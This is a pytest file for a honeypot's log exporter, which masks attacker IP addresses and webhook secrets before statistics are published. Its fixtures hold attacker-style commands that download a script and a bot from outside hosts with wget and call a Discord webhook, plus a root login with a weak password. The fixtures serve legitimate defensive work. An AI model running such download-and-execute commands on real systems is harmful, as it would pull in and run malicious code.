# Tests for the exporter, the privacy gate between the trap and the website.

import json

from collector.export import clean, export


def write_log(folder, events):
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "cowrie.json").write_text("\n".join(json.dumps(e) for e in events) + "\n")


def session(sid, ip, *extra):
    base = [{"session": sid, "eventid": "cowrie.session.connect", "src_ip": ip, "timestamp": f"2026-12-24T10:00:0{sid[-1]}Z"}]
    return base + [dict(e, session=sid, src_ip=ip) for e in extra]


def test_clean_masks_ips_and_secrets():
    cmd = "wget http://45.1.2.3/x.sh; curl https://discord.com/api/webhooks/9/abc"
    out = clean(cmd)
    assert "45.1.2.xx" in out and "45.1.2.3" not in out
    assert "webhooks/9" not in out


def test_export_writes_three_files_with_no_real_ips(tmp_path):
    logs = tmp_path / "logs"
    write_log(logs, session("s1", "45.1.2.3",
                            {"eventid": "cowrie.login.success", "username": "root", "password": "123456"},
                            {"eventid": "cowrie.command.input", "input": "wget http://45.9.9.9/bot"}))
    stats = export(logs, tmp_path / "out")

    files = {p.name for p in (tmp_path / "out").iterdir()}
    assert files == {"attacks.json", "stats.json", "dex.json"}
    everything = "".join(p.read_text() for p in (tmp_path / "out").iterdir())
    assert "45.1.2.3" not in everything and "45.9.9.9" not in everything
    assert stats["sessions"] == 1
    assert stats["top_passwords"] == [["123456", 1]]


def test_my_own_ip_is_left_out(tmp_path):
    logs = tmp_path / "logs"
    write_log(logs, session("s1", "45.1.2.3") + session("s2", "198.51.100.7"))
    stats = export(logs, tmp_path / "out", my_ips=("198.51.100.7",))
    attacks = json.loads((tmp_path / "out" / "attacks.json").read_text())
    assert stats["sessions"] == 1
    assert [a["ip"] for a in attacks] == ["45.1.2.xx"]


def test_newest_attacks_come_first(tmp_path):
    logs = tmp_path / "logs"
    write_log(logs, session("s1", "1.1.1.1") + session("s2", "2.2.2.2"))
    export(logs, tmp_path / "out")
    attacks = json.loads((tmp_path / "out" / "attacks.json").read_text())
    assert attacks[0]["ip"] == "2.2.2.xx"